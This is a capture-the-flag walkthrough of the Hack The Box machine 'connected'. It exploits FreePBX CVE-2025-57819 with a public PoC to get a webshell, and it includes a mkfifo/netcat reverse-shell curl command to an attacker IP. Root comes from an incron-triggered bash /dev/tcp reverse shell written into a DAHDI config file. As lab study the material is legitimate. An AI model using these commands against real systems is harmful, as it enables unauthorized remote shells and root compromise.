# connected

enumeartion

nmap 

```bash
nmap -A <target ip>
```

![VirtualBox_Parrot HTB_02_12_2026_10_31_45.png](connected/018ecd8d-058d-4ffa-aef0-1f3f653a2fba.png)

We can see that there is a web server we can try to interact with. The server cannot be reached, so try adding it to `/etc/hosts`.

```bash
echo "<target IP connected.htb" | sudo tee -a /etc/hostswe can
```

![VirtualBox_Parrot HTB_02_12_2026_10_41_27.png](connected/d9c87893-a7a3-424e-afd2-219cb93d5de6.png)

The FreePBX version shown below helped us identify [CVE-2025-57819](https://github.com/Neobee714/CVE-2025-57819-POC.git)[.](http://CVE-2025-57819.So) Now we can search for a PoC.

-16.0.40.7

quick start

```bash
# Clone
git clone git@github.com:Neobee714/CVE-2025-57819-POC.git
cd CVE-2025-57819-POC

# Install dependency
pip install requests

# Basic usage
python exploit.py <target>

# Drop into interactive shell after injection
python exploit.py <target> --shell

# Execute a single command
python exploit.py <target> --cmd "cat /etc/passwd"
```

usage 

```bash
usage: exploit.py [-h] [-p PORT] [--shell] [--cmd CMD]
                  [--param PARAM] [--no-wait] [-v]
                  target

CVE-2025-57819 – FreePBX SQLi → Cron → WebShell

positional arguments:
  target                target hostname or IP (with optional scheme)

options:
  -h, --help            show this help message and exit
  -p, --port PORT       port (default: 80/443)
  --shell               drop into interactive shell after injection
  --cmd CMD             execute a single command via the webshell
  --param PARAM         webshell query-string parameter (default: cmd)
  --no-wait             skip the webshell-verification poll
  -v, -vv               increase verbosity (-v info, -vv debug)
```

![VirtualBox_Parrot HTB_02_12_2026_10_41_27.png](connected/fbb7f30e-a51c-411c-bbab-f73db5b8ba98.png)

When the web shell is live, it means the PoC was successful, so we can use a reverse shell.

![VirtualBox_Parrot HTB_02_12_2026_10_41_27.png](connected/VirtualBox_Parrot_HTB_02_12_2026_10_41_27.png)

```bash
curl "http://connected.htb/shell.php?cmd=rm+/tmp/f;mkfifo+/tmp/f;cat+/tmp/f|/bin/sh+-i+2>%261|nc+10.10.14.179+4444+>/tmp/f"
```

Meanwhile, start a listener.

```bash
nc -lvnp 4444
```

![VirtualBox_Parrot HTB_02_12_2026_11_05_28.png](connected/VirtualBox_Parrot_HTB_02_12_2026_11_05_28.png)

Privilege escalation

To make things more convenient, let’s upgrade our shell.

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
ctrl+z
stty raw -echo 
fg
export TERM=xterm
cd /etc
ls
```

![VirtualBox_Parrot HTB_02_12_2026_11_13_38.png](connected/a96b5afd-6f83-4eaf-bc9c-b01b4ca0eae4.png)

`/etc/incron.d` is a directory where Linux systems can store **incron** configuration files. Incron watches files or directories for events—such as a file being created, changed, or deleted—and can run a configured command in response.

It’s similar in purpose to `/etc/cron.d`, but cron runs jobs on a schedule, while incron reacts to filesystem events.

![VirtualBox_Parrot HTB_02_12_2026_11_13_38.png](connected/f25a1ee3-fb41-4a0b-9ad3-7ac0f65bf3a2.png)

explain the image syntax

<aside>
💡

An entry in an `incron.d` file generally has three fields:

```
<path> <event-mask> <command>
```

- **`<path>`** — file or directory to watch, such as `/var/log/myapp`.
- **`<event-mask>`** — one or more filesystem events that trigger the command. Common ones include `IN_CREATE`, `IN_MODIFY`, `IN_CLOSE_WRITE`, `IN_DELETE`, and `IN_MOVED_TO`.
- **`<command>`** — command to run when a matching event occurs.

For example:

```
/var/log/myapp IN_CLOSE_WRITE /usr/local/bin/process-log
```

This runs `process-log` when a file in the watched directory is closed after being written. In the command, incron provides substitutions such as **`$@`** for the watched path, **`$#`** for the event-related file name, and **`$%`** for the event flags.

Each non-comment rule is typically on its own line. Exact behavior can depend on the installed incron version and configuration.

</aside>

we see the dahdi _restart can be exploit souse the command below  

```bash
echo -n "bash -i >& /dev/tcp/<tn0>/<port> 0>&1" > /etc/dahdi/init.conf
cat /etc/dahdi/init.conf
nc -lvnp <port> #in new terminal
touch /var/spool/asterisk/sysadmin/dahdi_restart
```

---

You should now have a root shell.